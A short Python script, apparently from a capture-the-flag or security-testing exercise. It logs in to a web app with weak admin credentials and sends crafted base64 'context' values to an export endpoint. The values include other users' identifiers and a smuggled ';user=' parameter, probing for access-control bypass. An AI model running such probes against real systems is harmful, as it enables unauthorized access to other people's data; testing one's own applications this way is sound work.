from h import S, txt
import json, base64
s=S(); s.post("/login",{"username":"admin","password":"123456"})
def P(payload):
    st,hd,bd=s.req("POST","/api/export",json.dumps(payload),{"Content-Type":"application/json"})
    print(json.dumps(payload)[:120],"=>",st,txt(bd)[:500]); print()
def b(x): return base64.b64encode(x if isinstance(x,bytes) else x.encode()).decode()
P({"context": b("order:11111111-1111-1111-1111-111111111111")})
P({"context": b("user:yunbai")})
P({"context": b("order:")})
P({"context": "AAAA"})
P({"context": b("order:796069b7-8e61-4784-a304-fa2d2964efc2;user=yunbai")})
P({"context": b('{"user":"yunbai"}')})
P({"context": b("order:796069b7-8e61-4784-a304-fa2d2964efc2"),"range":{"start":"2020-01-01","end":"2030-01-01"}})
